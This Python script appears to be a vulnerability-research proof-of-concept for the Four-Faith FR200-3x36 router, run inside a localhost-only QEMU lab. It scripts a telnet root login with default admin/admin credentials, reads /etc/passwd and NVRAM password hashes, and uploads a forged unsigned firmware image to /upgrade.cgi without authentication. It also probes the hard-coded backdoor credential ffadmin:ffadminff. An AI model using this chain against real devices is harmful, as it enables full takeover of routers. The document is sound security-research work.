#!/usr/bin/env python3
"""B04-13 (Four-Faith FR200-3x36) PoC driver.

Boots the unmodified vendor rootfs (built by build_lab.sh) in qemu-system-mipsel (Malta),
waits for the vendor httpd and then talks to it only through host ports bound to 127.0.0.1:

  0. Telnet (TCP/23, enabled by default) login admin/admin -> root shell. The session is
     saved as evidence and doubles as the guest command channel for the lab steps.
  A. Factory-default state: POST /upgrade.cgi with a body that is NOT a valid image,
     with different HTTP Basic credentials -> which requests reach the upgrade handler.
  B. Factory-default state: a forged uImage (valid 64-byte magic/arch/type header, ZERO
     header/data CRC, junk payload) is POSTed. A guest-only stand-in for /sbin/write (the
     emulated board has no MTD device) records how the vendor httpd invoked the flasher
     and keeps the bytes it would have handed to the "linux" partition.
  E. After the admin password is changed in NVRAM, the same probes are repeated: this
     isolates (a) the "factory default password => no authentication" behaviour of httpd
     and (b) the hard-coded ffadmin:ffadminff backdoor credential.
  D. The real vendor `write` (multi-call rc) on the same flow (no MTD in emulation).

Output directory: console.log (ttyS0), probes/*.txt (raw HTTP), telnet_login.txt,
poc_log.txt (readable transcript), result.json. One VM; it is terminated at the end.
usage: run_poc.py [out_dir]
"""
import base64, hashlib, http.client, json, re, shlex, socket, struct, subprocess as sp, sys, time
from pathlib import Path

HERE = Path(__file__).resolve().parent
R = HERE.parent.parent
W = R / '_work'
OUT = Path(sys.argv[1]) if len(sys.argv) > 1 else W / 'run'
OUT.mkdir(parents=True, exist_ok=True)
(OUT / 'probes').mkdir(exist_ok=True)
GUEST_IP = '192.168.4.1'
KERNEL = Path.home() / 'datasets/kernels/vmlinux-4.19.0-21-4kc-malta'
NEWPW = 'Lab-Pw-2026'
NEWPW_SET = 'Lab-Pw-2026'          # the vendor nvram CLI stores crypt(NEWPW_SET) (MD5 crypt) in NVRAM
LOG = (OUT / 'poc_log.txt').open('w', buffering=1)
def log(s=''):
    print(s, flush=True); LOG.write(s + '\n')

def free_port():
    with socket.socket() as s:
        s.bind(('127.0.0.1', 0)); return s.getsockname()[1]
p80, p23 = free_port(), free_port()
CON = OUT / 'console.sock'

# ---------------------------------------------------------------- forged image
def uimage(payload, hcrc=0, dcrc=0, name=b'FORGED-B04-13'):
    hdr = struct.pack('>IIIIIIIBBBB32s', 0x27051956, hcrc, 0, len(payload), 0x80001000, 0x8000F500,
                      dcrc, 5, 5, 2, 0, name.ljust(32, b'\0'))
    return hdr + payload
# 48 KiB of non-kernel data: marker + counter bytes (nothing here is a bootable kernel)
payload = b'B04-13 FORGED PAYLOAD - not a kernel, no signature, CRC fields are zero\n' + b''.join(struct.pack('>I', i) for i in range(0x3000))
FORGED = uimage(payload)
(OUT / 'forged_uimage.bin').write_bytes(FORGED)
FORGED_MD5 = hashlib.md5(FORGED).hexdigest()
log('[host] forged image: %d bytes (64-byte uImage header: magic=0x27051956 arch=5 type=2 hcrc=0 dcrc=0 + %d bytes junk), md5=%s' % (len(FORGED), len(payload), FORGED_MD5))

def multipart(data, filename):
    b = '----B04-13PoCBoundary'
    body = ('--%s\r\nContent-Disposition: form-data; name="file"; filename="%s"\r\nContent-Type: application/octet-stream\r\n\r\n' % (b, filename)).encode() \
        + data + ('\r\n--%s--\r\n' % b).encode()
    return body, 'multipart/form-data; boundary=%s' % b

# ---------------------------------------------------------------- HTTP helper
def req(method, path, body=None, ctype=None, auth=None, timeout=60, tag='probe'):
    c = http.client.HTTPConnection('127.0.0.1', p80, timeout=timeout)
    hdrs = {'Host': GUEST_IP, 'Connection': 'close'}
    if method == 'POST': hdrs['Referer'] = 'http://%s/Upgrade.asp' % GUEST_IP
    if ctype: hdrs['Content-Type'] = ctype
    if auth is not None: hdrs['Authorization'] = 'Basic ' + base64.b64encode(auth.encode()).decode()
    t0 = time.monotonic()
    try:
        c.request(method, path, body=body, headers=hdrs)
        r = c.getresponse()
        rheaders = r.getheaders(); data = r.read(); status = r.status; reason = r.reason
    except Exception as ex:
        rheaders, data, status, reason = [], b'', None, repr(ex)
    c.close()
    raw = (('HTTP/1.0 %s %s\r\n' % (status, reason) if status else 'ERROR %s\r\n' % reason)
           + ''.join('%s: %s\r\n' % kv for kv in rheaders) + '\r\n').encode('latin1') + data
    (OUT / 'probes' / (tag + '.txt')).write_bytes(raw)
    dt = time.monotonic() - t0
    www = dict(rheaders).get('WWW-Authenticate')
    text = re.sub(r'\s+', ' ', re.sub(rb'<[^>]+>', b' ', re.sub(rb'(?s)<script.*?</script>|<!--.*?-->', b'', data)).decode('latin1')).strip()
    log('[http] %-22s %-22s -> %s %s | %d body bytes | %.2fs%s' % (
        '%s %s' % (method, path), auth or '-', status, reason, len(data), dt, (' | ' + www) if www else ''))
    if text: log('       page text: %s' % text[:150])
    return status, rheaders, data

# ---------------------------------------------------------------- telnet session (guest command channel)
class Telnet:
    def __init__(self, port, logfile):
        self.t = socket.create_connection(('127.0.0.1', port), timeout=10); self.t.settimeout(0.5)
        self.f = open(logfile, 'wb'); self.n = 0
    def _raw(self, sec):
        end = time.monotonic() + sec; out = b''
        while time.monotonic() < end:
            try:
                d = self.t.recv(4096)
                if not d: break
            except socket.timeout:
                continue
            i = 0
            while i < len(d):
                if d[i] == 0xff and i + 2 < len(d) and d[i + 1] >= 0xfb:
                    verb, opt = d[i + 1], d[i + 2]
                    if verb in (0xfd, 0xfe): self.t.sendall(bytes([0xff, 0xfc, opt]))   # DO/DONT -> WONT
                    elif verb == 0xfb: self.t.sendall(bytes([0xff, 0xfe, opt]))        # WILL    -> DO
                    i += 3
                elif d[i] == 0xff and i + 1 < len(d) and d[i + 1] == 0xfa:            # SB ... SE
                    j = d.find(b'\xff\xf0', i); i = len(d) if j < 0 else j + 2
                else:
                    out += bytes([d[i]]); i += 1
        self.f.write(out); self.f.flush(); return out
    def until(self, sec, needle):
        end = time.monotonic() + sec; out = b''
        while time.monotonic() < end:
            out += self._raw(0.5)
            if needle in out.replace(b'\x00', b''): break
        return out
    def login(self, user, pw):
        tr = [self.until(6, b'ogin')]
        self.t.sendall(user.encode() + b'\r\n'); tr.append(b'[host] >> ' + user.encode() + b'\r\n' + self.until(6, b'assword'))
        self.t.sendall(pw.encode() + b'\r\n'); tr.append(b'[host] >> ' + pw.encode() + b'\r\n' + self.until(4, b'# '))
        txt = b''.join(tr).decode('latin1')
        clean = re.sub(r'\x1b\[[0-9;?]*[A-Za-z]', '', txt).replace('\r\n', '\n').replace('\r', '')
        log('[telnet] 127.0.0.1:%d -> 192.168.4.1:23, login %s / %s:\n' % (p23, user, pw)
            + '\n'.join('    ' + l for l in clean.split('\n') if l.strip()))
        return txt
    def cmd(self, c, timeout=30):
        self.n += 1; m = self.n
        self._raw(0.2)
        self.t.sendall(('echo "S-""%d"\n' % m).encode()); self._raw(0.3)
        self.t.sendall((c + '\necho "R-""%d: rc=$?"\n' % m).encode())
        out = b''; end = time.monotonic() + timeout
        pat = ('R-%d: rc=' % m).encode()
        while time.monotonic() < end:
            out += self._raw(0.5)
            k = out.find(pat)
            if k >= 0 and out.find(b'\n', k) >= 0: break
        txt = out.decode('latin1').replace('\r\n', '\n').replace('\r', '')
        rc = re.search(r'R-%d: rc=(\d+)' % m, txt)
        body = txt.split('S-%d\n' % m, 1)[-1]
        body = re.split(r'R-%d: rc=' % m, body)[0]
        log('[guest] $ %s\n%s\n[guest] rc=%s' % (c, body.strip('\n'), rc.group(1) if rc else '?'))
        return body

# ---------------------------------------------------------------- QEMU
def port_open(p, t=1.0):
    try:
        with socket.create_connection(('127.0.0.1', p), timeout=t): return True
    except OSError: return False
def wait_http(total=130):
    t0 = time.monotonic()
    while time.monotonic() - t0 < total:
        if proc.poll() is not None: return False
        if port_open(p80):
            st, _, _ = req('GET', '/', timeout=5, tag='A0_get_root_t%d' % int(time.monotonic() - boot_t0))
            if st == 200: return True
        time.sleep(2)
    return False

cmd = ['/usr/bin/qemu-system-mipsel', '-M', 'malta', '-cpu', '24Kf', '-accel', 'tcg', '-m', '256', '-nodefaults',
       '-no-reboot', '-display', 'none', '-monitor', 'none',
       '-chardev', 'socket,id=con,path=%s,server=on,wait=off,logfile=%s' % (CON, OUT / 'console.log'), '-serial', 'chardev:con',
       '-kernel', str(KERNEL), '-initrd', str(W / 'guest.cpio'),
       '-append', 'console=ttyS0,115200 rdinit=/lab/early panic=-1 loglevel=7',
       '-netdev', 'user,id=lan,restrict=on,ipv6=off,net=192.168.4.0/24,host=192.168.4.2,'
       'hostfwd=tcp:127.0.0.1:%d-%s:80,hostfwd=tcp:127.0.0.1:%d-%s:23' % (p80, GUEST_IP, p23, GUEST_IP),
       '-device', 'pcnet,netdev=lan,mac=52:54:00:04:13:01']
(OUT / 'qemu.txt').write_text(shlex.join(cmd) + '\n')
log('[host] date: %s' % time.strftime('%Y-%m-%d %H:%M:%S %z'))
log('[host] qemu: ' + shlex.join(cmd))
others = sp.run(['pgrep', '-a', 'qemu-system'], stdout=sp.PIPE, text=True).stdout
(OUT / 'qemu.before.txt').write_text(others)
if str(W) + '/' in others: sys.exit('a B04-13 VM is already running')
boot_t0 = time.monotonic()
proc = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=sp.DEVNULL, stderr=(OUT / 'qemu.stderr').open('wb'))
result = {'host_port_http': p80, 'host_port_telnet': p23, 'forged_md5': FORGED_MD5, 'forged_len': len(FORGED), 'probes': {}}
def note(k, v): result['probes'][k] = v
sh = None
try:
    if not wait_http(): raise SystemExit('vendor httpd did not answer (see console.log)')
    result['boot_s'] = round(time.monotonic() - boot_t0, 1)
    log('[host] vendor httpd answered HTTP 200 after %.1fs' % (time.monotonic() - boot_t0))
    # ---- 0. telnet with the factory default credentials (also the lab command channel)
    sh = Telnet(p23, OUT / 'telnet_login.txt')
    time.sleep(3)
    tr = sh.login('admin', 'admin')
    note('telnet_admin_admin_root_shell', ('uid=0' in sh.cmd('id')) and 'BusyBox' in tr)
    sh.cmd('ls -l /proc/1/exe; uname -m')
    sh.cmd('export LD_PRELOAD=/lab/libnvram_busd.so; echo "http_passwd=$(nvram get http_passwd)"')   # same NVRAM stand-in the vendor httpd talks to
    sh.cmd('ps | grep -E "httpd|telnetd|cron" | grep -v grep')
    sh.cmd('netstat -ln | grep -E "^(tcp|udp)"')
    sh.cmd('echo "http_username=$(nvram get http_username) http_passwd=$(nvram get http_passwd) telnetd_enable=$(nvram get telnetd_enable) http_wanport=$(nvram get http_wanport) remote_management=$(nvram get remote_management)"')
    sh.cmd('cat /etc/passwd')
    junk_body, junk_ct = multipart(b'JUNK-NOT-AN-IMAGE ' * 16, 'junk.bin')
    body, ct = multipart(FORGED, 'forged_uimage.bin')
    # ---- A. factory-default credentials in NVRAM
    log('===== A. factory-default state (http_passwd = factory crypt hash) =====')
    st, h, d = req('GET', '/Upgrade.asp', timeout=20, tag='A0_get_Upgrade.asp_noauth')
    note('A_get_Upgrade.asp_noauth', st)
    for tag, auth in (('A1_noauth', None), ('A2_admin_wrong', 'admin:wrong-password'), ('A3_admin_admin', 'admin:admin'), ('A4_ffadmin', 'ffadmin:ffadminff')):
        st, h, d = req('POST', '/upgrade.cgi', junk_body, junk_ct, auth, 30, 'A_' + tag)
        note(tag, {'status': st, 'upgrade_handler_ran': b'upgrad_en.js' in d or b'fail.mess' in d, 'www_authenticate': dict(h).get('WWW-Authenticate')})
    # ---- B. forged unsigned image, flasher stand-in installed in the guest (RAM only)
    log('===== B. forged uImage (zero CRC fields, junk payload) =====')
    sh.cmd('rm -f /sbin/write; cat > /sbin/write <<\'EOF\'\n#!/bin/sh\n# B04-13 lab stand-in for the flasher: the emulated board has no MTD device.\n'
           '# Records how the vendor httpd called "write" and keeps the bytes it would hand to the flash.\n'
           'echo "[lab-write] argv: write $* (pid $$)" >> /lab/write.log\n'
           'cat <"$1" >/tmp/fake_mtd_linux.bin\n'
           'echo "[lab-write] captured $(wc -c </tmp/fake_mtd_linux.bin) bytes, md5 $(md5sum </tmp/fake_mtd_linux.bin) -> /tmp/fake_mtd_linux.bin" >> /lab/write.log\n'
           'EOF\nchmod 755 /sbin/write; ls -l /sbin/write')
    st, h, d = req('POST', '/upgrade.cgi', body, ct, None, 120, 'B1_forged_noauth')
    note('B1_forged_noauth_status', st)
    time.sleep(2)
    wl = sh.cmd('cat /lab/write.log')
    note('B1_write_invoked', 'argv: write /tmp/upload' in wl)
    note('B1_write_log', wl.strip())
    cap = sh.cmd('wc -c /tmp/fake_mtd_linux.bin; md5sum /tmp/fake_mtd_linux.bin; echo "--- first %d bytes:"; head -c %d /tmp/fake_mtd_linux.bin | md5sum; echo "--- bytes after the image (multipart trailer):"; tail -c %d /tmp/fake_mtd_linux.bin | od -c | head -3; echo "--- header:"; head -c 64 /tmp/fake_mtd_linux.bin | hexdump -C | head -4'
                     % (len(FORGED), len(FORGED), 49317 - len(FORGED)))
    note('B1_captured_first_bytes_md5_matches_forged', FORGED_MD5 in cap)
    sh.cmd('ls -l /tmp/upload* /tmp/action 2>&1; echo "[/tmp/action] $(cat /tmp/action)"; echo "--- /lab/web.log:"; tail -c 500 /lab/web.log')
    # ---- E. admin password changed -> what still gets through
    log('===== E. admin password changed in NVRAM =====')
    chg = sh.cmd('nvram set http_passwd %s; echo "http_passwd now: $(nvram get http_passwd)"' % NEWPW_SET)
    note('E_passwd_changed', 'http_passwd now: $1$' in chg)
    st, h, d = req('GET', '/Upgrade.asp', timeout=20, tag='E0_get_Upgrade.asp_noauth')
    note('E_get_Upgrade.asp_noauth', st)
    for tag, auth in (('E1_noauth', None), ('E2_admin_admin', 'admin:admin'), ('E3_admin_newpw', 'admin:' + NEWPW), ('E4_ffadmin', 'ffadmin:ffadminff')):
        st, h, d = req('POST', '/upgrade.cgi', junk_body, junk_ct, auth, 30, 'E_' + tag)
        note(tag, {'status': st, 'upgrade_handler_ran': b'upgrad_en.js' in d or b'fail.mess' in d, 'www_authenticate': dict(h).get('WWW-Authenticate')})
    sh.cmd('cat /lab/write.log')
    # ---- D. the real vendor flasher (multi-call rc) on the same flow
    log('===== D. real vendor write (rc) without MTD =====')
    sh.cmd('rm -f /sbin/write; ln -s rc /sbin/write; ls -l /sbin/write /sbin/rc; ls -l /dev/mtd* 2>&1 | head -2; cat /proc/mtd 2>&1 | head -2')
    sh.cmd('printf "\047\005\031\126" | dd of=/tmp/uimage_test.bin bs=4 count=1 2>/dev/null; dd if=/dev/zero of=/tmp/uimage_test.bin bs=64 count=16 conv=notrunc 2>/dev/null; /sbin/write /tmp/uimage_test.bin linux; echo "vendor write rc=$?"')
    st, h, d = req('POST', '/upgrade.cgi', body, ct, 'ffadmin:ffadminff', 120, 'D1_forged_ffadmin_real_write')
    note('D1_real_write_status', st)
    sh.cmd('sleep 3; ls -l /tmp/upload* 2>&1; echo "[/tmp/action] $(cat /tmp/action)"; ps | grep -E "httpd|write" | grep -v grep; echo "--- /lab/web.log:"; tail -c 600 /lab/web.log')
    sh.f.close()
    result['qemu_exited_on_own'] = proc.poll() is not None
finally:
    if proc.poll() is None:
        proc.terminate()
        try: proc.wait(timeout=8)
        except sp.TimeoutExpired: proc.kill(); proc.wait()
    result['qemu_exit'] = proc.returncode
    result['duration_s'] = round(time.monotonic() - boot_t0, 1)
    after = sp.run(['pgrep', '-a', 'qemu-system'], stdout=sp.PIPE, text=True).stdout
    (OUT / 'qemu.after.txt').write_text(after)
    result['own_vm_left_running'] = str(W) + '/' in after
    (OUT / 'result.json').write_text(json.dumps(result, indent=2) + '\n')
    log('[host] VM stopped (qemu exit %s) after %.1fs, own VM left running: %s' % (proc.returncode, result['duration_s'], result['own_vm_left_running']))
